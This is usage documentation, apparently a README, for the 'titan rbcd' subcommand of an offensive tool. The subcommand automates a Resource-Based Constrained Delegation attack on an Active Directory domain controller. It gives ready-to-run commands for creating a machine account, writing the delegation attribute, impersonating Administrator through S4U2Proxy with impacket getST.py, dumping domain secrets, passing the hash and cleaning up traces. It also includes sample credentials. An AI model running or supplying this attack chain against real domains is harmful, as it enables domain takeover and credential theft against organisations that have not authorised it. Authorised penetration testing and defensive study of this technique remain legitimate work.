# titan rbcd

Resource-Based Constrained Delegation attack chain via Titanis Ldap + Reg, impacket getST.py.

Requires `addcomputer.py` and `getST.py` on PATH (impacket).

## Subcommands

| Subcommand | |
|---|---|
| `full` | Create machine account → write RBCD → S4U2Proxy → dump → cleanup |
| `setup` | Write RBCD attribute only, print manual follow-up commands |
| `dump` | S4U2Proxy + secretsdump assuming RBCD is already configured |
| `cleanup` | Remove `msDS-AllowedToActOnBehalfOfOtherIdentity` from target |

---

## full

One-shot attack. Requires write access to the target computer object (e.g. via `GenericWrite`, `WriteProperty`).

```bash
titan rbcd full --delegate-to ECORP-DC$ ECORP/user:'pass'@192.168.15.40

# Custom machine account name and password
titan rbcd full --delegate-to ECORP-DC$ \
    --delegate-from mybox --machine-pass 'Summer2024!' \
    ECORP/user:'pass'@192.168.15.40

# Keep RBCD attribute after dumping (skip cleanup)
titan rbcd full --delegate-to ECORP-DC$ --no-cleanup \
    ECORP/user:'pass'@192.168.15.40

# Impersonate a specific user
titan rbcd full --delegate-to ECORP-DC$ --impersonate Administrator \
    ECORP/user:'pass'@192.168.15.40
```

### Flags
| Flag | Default | |
|---|---|---|
| `--delegate-to COMPUTER$` | | Target computer to configure RBCD on |
| `--delegate-from NAME` | auto-generated | Machine account to create/use |
| `--machine-pass PASS` | `Titanis1!` | Password for the machine account |
| `--impersonate USER` | `Administrator` | User to impersonate via S4U |
| `--no-cleanup` | | Skip removal of RBCD attribute after dump |
| `-o FILE` | | Write dump output to file |

---

## setup

Write the RBCD attribute and print the manual follow-up commands. Use when you want to run getST.py or secretsdump manually.

```bash
titan rbcd setup --delegate-to ECORP-DC$ ECORP/user:'pass'@192.168.15.40
```

---

## dump

S4U + secretsdump assuming the RBCD attribute is already in place.

```bash
titan rbcd dump -d ECORP -dc-ip ecorp-dc.ecorp.local \
    --delegate-to ECORP-DC$ --delegate-from mybox \
    --machine-pass 'Summer2024!'

# Pass-the-hash for the machine account
titan rbcd dump -d ECORP -dc-ip ecorp-dc.ecorp.local \
    --delegate-to ECORP-DC$ --delegate-from mybox \
    --machine-hash <NT>
```

### Flags
| Flag | |
|---|---|
| `-d DOMAIN` | Domain (required) |
| `-dc-ip FQDN` | DC hostname to connect to |
| `--delegate-to COMPUTER$` | Target computer |
| `--delegate-from NAME$` | Machine account with delegation rights |
| `--machine-pass PASS` | Machine account password |
| `--machine-hash NT` | Machine account NT hash (mutually exclusive with `--machine-pass`) |
| `--impersonate USER` | User to impersonate (default: `Administrator`) |

---

## cleanup

Remove the RBCD attribute. Use the same auth args as `setup`.

```bash
titan rbcd cleanup --delegate-to ECORP-DC$ ECORP/user:'pass'@192.168.15.40
```

---

## Full flow example

```bash
# 1. Setup — write RBCD, create machine account, print getST commands
titan rbcd setup --delegate-to ECORP-DC$ --delegate-from pwned \
    --machine-pass 'Titanis1!' ECORP/veeam-admin:'B@ckupP@ssw0rd'@192.168.15.40

# 2. Get service ticket
getST.py -spn 'cifs/ecorp-dc.ecorp.local' -impersonate Administrator \
    -dc-ip 192.168.15.40 'ECORP/pwned$:Titanis1!'

# 3. Dump with ccache
KRB5CCNAME=Administrator@cifs_ecorp-dc.ecorp.local@ECORP.ccache \
    titan dump -k -no-pass -t ecorp-dc.ecorp.local

# 4. Cleanup
titan rbcd cleanup --delegate-to ECORP-DC$ \
    ECORP/veeam-admin:'B@ckupP@ssw0rd'@192.168.15.40
```

Or just run `titan rbcd full` to do all of the above automatically.
